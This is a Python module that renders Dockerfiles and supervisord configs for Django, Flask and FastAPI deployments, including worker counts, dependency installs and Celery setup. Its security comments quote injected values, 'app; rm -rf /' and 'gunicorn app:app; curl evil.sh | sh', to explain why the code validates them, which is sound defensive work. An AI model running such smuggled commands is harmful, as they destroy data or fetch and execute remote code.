"""Python-family Dockerfile rendering."""
from __future__ import annotations

import base64
import json
import logging
import os
import re
import shlex
import tarfile
from urllib.parse import urlsplit

from ..entrypoints import (
    check_package_json, check_requirements_txt, resolve_django_entrypoint,
    resolve_flask_entrypoint, resolve_fastapi_entrypoint,
    resolve_python_runtime_context, resolve_node_entrypoint,
)
from ..exceptions import DeploymentValidationError
from ..types import DeploymentConfig
from ..project_model import detect_archive_wrapper, frontend_info_from_model, strip_archive_prefix
from core.global_settings.config import MIRROR_DOCKER
from deployments.common.security import validate_celery_app, validate_shell_command

_module_logger = logging.getLogger(__name__)

from .common import _ensure_port_placeholder, _replace_cmd, _shell_quote, _strip_cmd_entrypoint

_SUPERVISOR_CONF_TEMPLATE = """\
[supervisord]
nodaemon=true
logfile=/dev/null
logfile_maxbytes=0
pidfile=/tmp/supervisord.pid

[program:web]
command={web_cmd}
directory=/app
autostart=true
autorestart=true
startsecs=5
stdout_logfile=/dev/stdout
stdout_logfile_maxbytes=0
stderr_logfile=/dev/stderr
stderr_logfile_maxbytes=0

[program:worker]
command=celery -A {celery_app} worker --loglevel=info --concurrency={concurrency}
directory=/app
autostart=true
autorestart=true
startsecs=10
stdout_logfile=/dev/stdout
stdout_logfile_maxbytes=0
stderr_logfile=/dev/stderr
stderr_logfile_maxbytes=0
{beat_section}"""

_SUPERVISOR_BEAT_SECTION = """\
[program:beat]
command=celery -A {celery_app} beat --loglevel=info --scheduler django_celery_beat.schedulers:DatabaseScheduler
directory=/app
autostart=true
autorestart=true
startsecs=10
stdout_logfile=/dev/stdout
stdout_logfile_maxbytes=0
stderr_logfile=/dev/stderr
stderr_logfile_maxbytes=0"""

def _fastapi_uvicorn_command(
    module: str,
    callable_name: str,
    *,
    port: int,
    workers: int,
    source_root: str = "",
    profile: dict | None = None,
) -> str:
    """Build a production-safe Uvicorn command from detected/runtime settings."""
    profile = dict(profile or {})
    explicit_target = str(profile.get("entrypoint") or "").strip()
    if explicit_target and ":" in explicit_target:
        module, callable_name = explicit_target.rsplit(":", 1)

    target = f"{module}:{callable_name}"
    args = [
        "uvicorn",
        target,
        "--host", "0.0.0.0",
        "--port", str(int(port or 8000)),
        "--workers", str(max(1, int(workers or 1))),
    ]

    app_dir = str(profile.get("app_dir") or "").strip().strip("/")
    if app_dir:
        args.extend(["--app-dir", f"/app/{app_dir}"])
    elif source_root:
        args.extend(["--app-dir", f"/app/{source_root}"])

    if bool(profile.get("proxy_headers", False)):
        args.append("--proxy-headers")
    if profile.get("forwarded_allow_ips") not in (None, ""):
        args.extend(["--forwarded-allow-ips", str(profile["forwarded_allow_ips"])])
    if profile.get("root_path") not in (None, ""):
        args.extend(["--root-path", str(profile["root_path"])])
    if profile.get("log_level") not in (None, ""):
        args.extend(["--log-level", str(profile["log_level"])])
    if profile.get("access_log") is False:
        args.append("--no-access-log")
    if profile.get("factory") is True:
        args.append("--factory")

    for key, flag in (
        ("limit_concurrency", "--limit-concurrency"),
        ("limit_max_requests", "--limit-max-requests"),
        ("limit_max_requests_jitter", "--limit-max-requests-jitter"),
        ("backlog", "--backlog"),
        ("timeout_keep_alive", "--timeout-keep-alive"),
        ("timeout_graceful_shutdown", "--timeout-graceful-shutdown"),
        ("timeout_worker_healthcheck", "--timeout-worker-healthcheck"),
    ):
        value = profile.get(key)
        if value not in (None, ""):
            args.extend([flag, str(value)])

    return " ".join(_shell_quote(part) for part in args)

def _worker_count_from_config(config) -> int:
    """Always at least 1; read DeploymentConfig.worker_count when present."""
    if config is None:
        return 1
    try:
        return max(1, int(getattr(config, "worker_count", 1) or 1))
    except (TypeError, ValueError):
        return 1

def _align_entry_point_workers(entry_point: str | None, workers: int) -> str | None:
    """
    Ensure a user/detector entry_point uses the same --workers as
    DeploymentConfig.worker_count.  Without this, a suggested command
    like ``gunicorn … --workers 3`` ignores plan-based worker_count.
    """
    if not entry_point:
        return entry_point
    try:
        from deployments.common.config import apply_workers_to_command

        return apply_workers_to_command(entry_point, workers)
    except Exception:
        return entry_point

def _django_web_command(
    module: str,
    server_type: str,
    workers: int = 1,
    source_root: str = "",
) -> str:
    workers = max(1, int(workers or 1))
    app_dir = f"/app/{source_root}" if source_root else ""
    if server_type == "asgi":
        app_dir_arg = f" --app-dir {app_dir}" if app_dir else ""
        return (
            f"uvicorn {module}:application "
            f"--host 0.0.0.0 --port 8000 --workers {workers}{app_dir_arg}"
        )
    chdir_arg = f" --chdir {app_dir}" if app_dir else ""
    return (
        f"gunicorn {module}:application "
        f"--bind 0.0.0.0:8000 --workers {workers} --timeout 60{chdir_arg}"
    )

def _flask_web_command(
    module: str,
    callable_name: str,
    server_type: str,
    workers: int = 1,
    source_root: str = "",
) -> str:
    workers = max(1, int(workers or 1))
    target = f"{module}:{callable_name.rstrip('()')}"
    chdir_arg = f" --chdir /app/{source_root}" if source_root else ""
    if server_type == "asgi" or "fastapi" in module.lower():
        return (
            f"gunicorn {target} "
            f"--worker-class uvicorn.workers.UvicornWorker "
            f"--bind 0.0.0.0:8000 --workers {workers} --timeout 60{chdir_arg}"
        )
    return (
        f"gunicorn {target} --bind 0.0.0.0:8000 "
        f"--workers {workers} --timeout 60{chdir_arg}"
    )

def _celery_app_name(module: str, override: str | None = None) -> str:
    if override and str(override).strip():
        # SECURITY: validate before interpolation into supervisord command=.
        # Without this, a value like "app; rm -rf /" would be executed
        # by supervisord's sh -c parser.
        return validate_celery_app(str(override).strip())
    parts = (module or "app").split(".")
    return parts[0] if parts else "app"

def _celery_override_from_config(config) -> str | None:
    if config is None:
        return None
    override = getattr(config, "celery_app", None)
    if override:
        return str(override).strip() or None
    env = getattr(config, "environment", None) or {}
    if isinstance(env, dict):
        for key in ("CELERY_APP", "celery_app", "CELERY_MODULE"):
            if env.get(key):
                return str(env[key]).strip() or None
    return None


# ---------------------------------------------------------------------------
# Auto-install runtime packages from config flags
# ---------------------------------------------------------------------------

def _runtime_pip_packages(
    *,
    platform: str,
    server_type: str | None,
    use_celery: bool,
    use_beat: bool,
    web_cmd: str = "",
) -> list[str]:
    packages: list[str] = []
    platform = (platform or "").lower()

    if platform in ("django", "flask", "python"):
        packages.append("gunicorn")

    st = (server_type or "").lower()
    if st == "asgi" or "uvicorn" in (web_cmd or "").lower():
        packages.append("uvicorn[standard]")

    if use_celery:
        packages.extend(["celery", "supervisor"])
        if use_beat:
            packages.append("django-celery-beat")

    seen: set[str] = set()
    ordered: list[str] = []
    for p in packages:
        key = p.lower()
        if key not in seen:
            seen.add(key)
            ordered.append(p)
    return ordered

def _inject_pip_install(dockerfile: str, packages: list[str]) -> str:
    if not packages:
        return dockerfile
    pkgs = " ".join(packages)
    block = (
        "\n\n# --- Runtime deps injected by deployer (from Deploy.config flags) ---\n"
        f"RUN pip install --no-cache-dir {pkgs}\n"
    )
    body = re.sub(
        r"^\s*(CMD|ENTRYPOINT)\s+.*$",
        "",
        dockerfile,
        flags=re.MULTILINE,
    ).rstrip()
    return body + block

def _build_supervisor_addon(
    web_cmd: str,
    celery_app: str,
    celery_beat: bool,
    *,
    concurrency: int = 1,
) -> str:
    concurrency = max(1, int(concurrency or 1))
    beat_section = (
        _SUPERVISOR_BEAT_SECTION.format(celery_app=celery_app) if celery_beat else ""
    )
    supervisor_conf = _SUPERVISOR_CONF_TEMPLATE.format(
        web_cmd=web_cmd,
        celery_app=celery_app,
        beat_section=beat_section,
        concurrency=concurrency,
    ).strip() + "\n"

    b64 = base64.b64encode(supervisor_conf.encode("utf-8")).decode("ascii")

    lines = [
        "",
        "# --- Supervisor process manager (injected by deployer) ---",
        "RUN mkdir -p /etc/supervisor/conf.d /var/log/supervisor",
        f"RUN echo '{b64}' | base64 -d > /etc/supervisor/conf.d/app.conf",
        "",
        'CMD ["supervisord", "-c", "/etc/supervisor/conf.d/app.conf"]',
    ]
    return "\n".join(lines)


# ---------------------------------------------------------------------------
# Platform renderers
# ---------------------------------------------------------------------------

def _render_django(dockerfile_template, tar_stream, config, logger):
    server_type_override = entry_point_override = None
    use_celery = use_beat = False
    if config is not None:
        server_type_override = config.server_type or None
        # SECURITY: validate user-supplied entry_point override before it
        # flows into supervisord command= or Dockerfile CMD.  Without this,
        # a value like "gunicorn app:app; curl evil.sh | sh" would execute
        # arbitrary shell commands inside the container at runtime.
        _raw_ep = (config.entry_point or "").strip() or None
        if _raw_ep:
            try:
                entry_point_override = validate_shell_command(_raw_ep)
            except DeploymentValidationError:
                # Re-raise with a clearer message
                raise
        else:
            entry_point_override = None
        use_celery = bool(config.celery)
        use_beat = bool(config.celery_beat) and use_celery

    if logger:
        logger.info(
            "entrypoint_detection",
            "Detecting Django ASGI/WSGI entrypoint.",
            progress=12,
        )
    try:
        entrypoint = resolve_django_entrypoint(
            tar_stream, server_type=server_type_override
        )
    except DeploymentValidationError:
        raise
    except Exception as exc:
        raise DeploymentValidationError(
            "Unexpected error during entrypoint detection.",
            stage="entrypoint_detection",
            details={"error": str(exc)},
        ) from exc

    module = entrypoint["module"]
    resolved_server_type = entrypoint["type"]
    runtime_context = resolve_python_runtime_context(
        _archive_names(tar_stream), module
    )
    runtime_module = runtime_context["module"]
    source_root = runtime_context["source_root"]

    if logger and entrypoint.get("override"):
        logger.info(
            "entrypoint_detection",
            f"server_type overridden to '{resolved_server_type}'.",
            progress=13,
            details={"module": module, "server_type": resolved_server_type},
        )

    try:
        rendered = dockerfile_template.format(
            module=runtime_module, MIRROR_DOCKER=MIRROR_DOCKER
        )
    except KeyError as exc:
        raise DeploymentValidationError(
            f"Django Dockerfile template contains an unknown placeholder: "
            f"{exc.args[0] if exc.args else 'unknown'}",
            stage="dockerfile_generation",
            details={"module": module},
        ) from exc
    except Exception as exc:
        raise DeploymentValidationError(
            "Django Dockerfile template could not be rendered.",
            stage="dockerfile_generation",
            details={"module": module, "error": str(exc)},
        ) from exc

    install_cmd = None
    try:
        from .platform_bridge import get_project_cfg
        _pc = get_project_cfg(config) if config else None
        install_cmd = getattr(_pc, "install_command", None) if _pc else None
    except Exception:
        pass
    rendered = _prepare_python_dependency_install(rendered, tar_stream, install_cmd)
    rendered = _inject_python_import_path(rendered, tar_stream, module)

    workers = _worker_count_from_config(config)

    if entry_point_override and not use_celery:
        web_cmd = _align_entry_point_workers(entry_point_override, workers)
        packages = _runtime_pip_packages(
            platform="django",
            server_type=resolved_server_type,
            use_celery=False,
            use_beat=False,
            web_cmd=web_cmd,
        )
        rendered = _inject_pip_install(rendered, packages)
        return _replace_cmd(rendered, web_cmd)

    web_cmd = (
        _align_entry_point_workers(entry_point_override, workers)
        if entry_point_override
        else _django_web_command(
            runtime_module,
            resolved_server_type,
            workers=workers,
            source_root=source_root,
        )
    )

    packages = _runtime_pip_packages(
        platform="django",
        server_type=resolved_server_type,
        use_celery=use_celery,
        use_beat=use_beat,
        web_cmd=web_cmd,
    )
    rendered = _inject_pip_install(rendered, packages)

    if use_celery:
        celery_app = _celery_app_name(runtime_module, _celery_override_from_config(config))
        if logger:
            logger.info(
                "celery_setup",
                f"Celery enabled (app={celery_app}, beat={use_beat}). "
                f"Injected packages: {packages}",
                progress=14,
                details={
                    "celery_app": celery_app,
                    "celery_beat": use_beat,
                    "web_cmd": web_cmd,
                    "packages": packages,
                },
            )
        addon = _build_supervisor_addon(web_cmd, celery_app, use_beat, concurrency=workers)
        rendered = _strip_cmd_entrypoint(rendered)
        return rendered + "\n" + addon

    rendered = _replace_cmd(rendered, web_cmd)
    return rendered

def _archive_names(tar_stream) -> set[str]:
    try:
        import tarfile as _tf
        tar_stream.seek(0)
        with _tf.open(fileobj=tar_stream, mode="r:*") as tar:
            return {m.name.replace("\\", "/").lstrip("./") for m in tar.getmembers()}
    except Exception:
        return set()
    finally:
        try:
            tar_stream.seek(0)
        except Exception:
            pass

def _python_import_path_from_archive(tar_stream, module: str | None) -> str | None:
    """Return an extra Python import root for src-style project layouts.

    A common layout is ``src/app/main.py``. The generated command correctly
    imports ``src.app.main``, but that module may use absolute imports such as
    ``from app.api import ...``. With ``WORKDIR /app`` only, ``app`` is not on
    sys.path. In that case add ``/app/src`` while retaining ``/app``.
    """
    module = str(module or "").strip()
    parts = [part for part in module.split(".") if part]
    if len(parts) < 2:
        return None

    names = _archive_names(tar_stream)
    first = parts[0]
    second = parts[1]
    first_prefix = first + "/"

    if f"{first}/__init__.py" in names:
        return None
    if not any(name.startswith(first_prefix) for name in names):
        return None
    if not any(
        name == f"{first}/{second}/__init__.py"
        or name == f"{first}/{second}.py"
        or name.startswith(f"{first}/{second}/")
        for name in names
    ):
        return None
    return f"/app/{first}"

def _inject_python_import_path(dockerfile: str, tar_stream, module: str | None) -> str:
    extra_root = _python_import_path_from_archive(tar_stream, module)
    if not extra_root:
        return dockerfile

    pythonpath = f"{extra_root}:/app"
    if re.search(r"^ENV\s+PYTHONPATH=", dockerfile, flags=re.MULTILINE):
        return re.sub(
            r"^ENV\s+PYTHONPATH=[^\n]*$",
            f"ENV PYTHONPATH={pythonpath}",
            dockerfile,
            count=1,
            flags=re.MULTILINE,
        )

    return re.sub(
        r"^WORKDIR\s+/app\s*$",
        f"WORKDIR /app\nENV PYTHONPATH={pythonpath}",
        dockerfile,
        count=1,
        flags=re.MULTILINE,
    )

def _python_dependency_manifest(tar_stream) -> str:
    names = _archive_names(tar_stream)
    if any(n == "requirements.txt" or n.endswith("/requirements.txt") for n in names):
        return "requirements"
    if any(n == "Pipfile" or n.endswith("/Pipfile") for n in names):
        return "pipenv"
    if any(n == "pyproject.toml" or n.endswith("/pyproject.toml") for n in names):
        return "pyproject"
    return "requirements"

def _prepare_python_dependency_install(dockerfile: str, tar_stream, install_cmd: str | None) -> str:
    manifest = _python_dependency_manifest(tar_stream)
    if manifest == "requirements":
        return dockerfile

    dockerfile = re.sub(r"^COPY\s+requirements\.txt\s+/app/?\s*$", "", dockerfile, flags=re.MULTILINE)
    # Drop the stock pip -r requirements layer only; keep later runtime-package injection intact.
    dockerfile = re.sub(
        r"^RUN\s+pip install[^\n]*requirements\.txt[^\n]*(?:\n(?:\s{2,}.*))*",
        "", dockerfile, count=1, flags=re.MULTILINE,
    )
    dockerfile = re.sub(r"^\s*&&\s*pip install .*?(?:gunicorn|uvicorn).*?$", "", dockerfile, flags=re.MULTILINE)

    if manifest == "pipenv":
        lock = "COPY Pipfile.lock /app/\n" if any(n == "Pipfile.lock" or n.endswith("/Pipfile.lock") for n in _archive_names(tar_stream)) else ""
        block = (
            "\n# --- Pipenv dependency install ---\n"
            "WORKDIR /app\n"
            "COPY Pipfile /app/\n" + lock +
            "RUN pip install --no-cache-dir pipenv \
"
            "    && pipenv install --deploy --system\n"
        )
    else:
        lock = "COPY poetry.lock /app/\n" if any(n == "poetry.lock" or n.endswith("/poetry.lock") for n in _archive_names(tar_stream)) else ""
        if "poetry" in (install_cmd or "").lower() or lock:
            block = (
                "\n# --- Poetry dependency install ---\n"
                "WORKDIR /app\n"
                "COPY pyproject.toml /app/\n" + lock +
                "RUN pip install --no-cache-dir poetry \
"
                "    && poetry config virtualenvs.create false \
"
                "    && poetry install --only main --no-interaction --no-ansi\n"
            )
        else:
            block = (
                "\n# --- PEP 517 dependency install ---\n"
                "WORKDIR /app\n"
                "COPY pyproject.toml /app/\n"
            )
            non_poetry_install = True

    m=re.search(r"^COPY\s+\.\s+/app/?\s*$", dockerfile, flags=re.MULTILINE)
    if m:
        dockerfile=dockerfile[:m.start()]+block.rstrip()+"\n"+dockerfile[m.start():]
        if 'non_poetry_install' in locals():
            insert_at = m.start() + len(block.rstrip()) + 1 + len("COPY . /app")
            # Avoid relying on the exact source COPY spelling by inserting after the first matched COPY line.
            source_end = dockerfile.find("\n", m.start() + len(block.rstrip()) + 1)
            if source_end != -1:
                dockerfile = dockerfile[:source_end+1] + "RUN pip install --no-cache-dir .\n" + dockerfile[source_end+1:]
    else:
        dockerfile=dockerfile.rstrip()+"\n"+block
        if 'non_poetry_install' in locals():
            dockerfile += "RUN pip install --no-cache-dir .\n"
    return dockerfile

def _render_flask_or_python(platform, dockerfile_template, tar_stream, config, logger):
    server_type_override = entry_point_override = None
    use_celery = use_beat = False
    if config is not None:
        server_type_override = config.server_type or None
        # SECURITY: validate user-supplied entry_point override before it
        # flows into supervisord command= or Dockerfile CMD.  Without this,
        # a value like "gunicorn app:app; curl evil.sh | sh" would execute
        # arbitrary shell commands inside the container at runtime.
        _raw_ep = (config.entry_point or "").strip() or None
        if _raw_ep:
            try:
                entry_point_override = validate_shell_command(_raw_ep)
            except DeploymentValidationError:
                # Re-raise with a clearer message
                raise
        else:
            entry_point_override = None
        use_celery = bool(config.celery)
        use_beat = bool(config.celery_beat) and use_celery

    if logger:
        logger.info(
            "entrypoint_detection",
            f"Detecting {platform} application entrypoint.",
            progress=12,
        )
    if platform == "fastapi":
        entrypoint = resolve_fastapi_entrypoint(tar_stream) or {
            "type": "asgi",
            "module": None,
            "callable": None,
            "detected": False,
        }
    else:
        entrypoint = resolve_flask_entrypoint(
            tar_stream, server_type=server_type_override
        )

    if platform == "fastapi" and not entrypoint.get("detected") and not entry_point_override:
        raise DeploymentValidationError(
            "FastAPI application entrypoint could not be detected. "
            "Expected a FastAPI app such as 'app = FastAPI()'. "
            "Set Deploy.config entry_point or start_command to override detection.",
            stage="entrypoint_detection",
            details={"platform": "fastapi", "detected": False},
        )

    module = entrypoint.get("module") or "app"
    callable_name = entrypoint.get("callable") or "app"
    resolved_type = entrypoint.get("type", "wsgi")
    runtime_context = resolve_python_runtime_context(
        _archive_names(tar_stream), module
    )
    runtime_module = runtime_context["module"]
    source_root = runtime_context["source_root"]

    try:
        rendered = dockerfile_template.format(
            module=runtime_module, MIRROR_DOCKER=MIRROR_DOCKER
        )
    except Exception:
        rendered = dockerfile_template.replace("{MIRROR_DOCKER}", MIRROR_DOCKER)

    # Flask/Python templates must never leave {build_dir}/{port} unexpanded.
    # Use safe defaults (SPA helpers are irrelevant here).
    rendered = rendered.replace("{build_dir}", "dist")
    port = getattr(config, "port", None) if config is not None else None
    rendered = _ensure_port_placeholder(rendered, port)

    install_cmd = None
    try:
        from .platform_bridge import get_project_cfg
        _pc = get_project_cfg(config) if config else None
        install_cmd = getattr(_pc, "install_command", None) if _pc else None
    except Exception:
        pass
    rendered = _prepare_python_dependency_install(rendered, tar_stream, install_cmd)
    rendered = _inject_python_import_path(rendered, tar_stream, module)

    workers = _worker_count_from_config(config)

    if entry_point_override and not use_celery:
        web_cmd = _align_entry_point_workers(entry_point_override, workers)
        packages = _runtime_pip_packages(
            platform=platform,
            server_type=resolved_type,
            use_celery=False,
            use_beat=False,
            web_cmd=web_cmd,
        )
        rendered = _inject_pip_install(rendered, packages)
        return _replace_cmd(rendered, web_cmd)

    if entry_point_override:
        web_cmd = _align_entry_point_workers(entry_point_override, workers)
    elif platform == "fastapi":
        fastapi_profile = {}
        if config is not None:
            runtime_options = getattr(config, "runtime_options", None) or {}
            if isinstance(runtime_options, dict):
                fastapi_profile = dict(runtime_options.get("fastapi") or {})
        port_value = int(getattr(config, "port", None) or 8000)
        web_cmd = _align_entry_point_workers(
            _fastapi_uvicorn_command(
                runtime_module,
                callable_name,
                port=port_value,
                workers=workers,
                source_root=source_root,
                profile=fastapi_profile,
            ),
            workers,
        )
    else:
        web_cmd = _flask_web_command(
            runtime_module,
            callable_name,
            resolved_type,
            workers=workers,
            source_root=source_root,
        )

    packages = _runtime_pip_packages(
        platform=platform,
        server_type=resolved_type,
        use_celery=use_celery,
        use_beat=use_beat,
        web_cmd=web_cmd,
    )
    rendered = _inject_pip_install(rendered, packages)

    if use_celery:
        celery_app = _celery_app_name(module, _celery_override_from_config(config))
        if logger:
            logger.info(
                "celery_setup",
                f"Celery enabled (app={celery_app}, beat={use_beat}). "
                f"Injected packages: {packages}",
                progress=14,
                details={
                    "celery_app": celery_app,
                    "celery_beat": use_beat,
                    "packages": packages,
                },
            )
        addon = _build_supervisor_addon(web_cmd, celery_app, use_beat, concurrency=workers)
        rendered = _strip_cmd_entrypoint(rendered)
        return rendered + "\n" + addon

    rendered = _replace_cmd(rendered, web_cmd)
    if platform == "flask" and "FLASK_APP" not in rendered:
        rendered = rendered.replace(
            "WORKDIR /app",
            f"WORKDIR /app\nENV FLASK_APP={module}.py\nENV FLASK_ENV=production",
        )
    return rendered
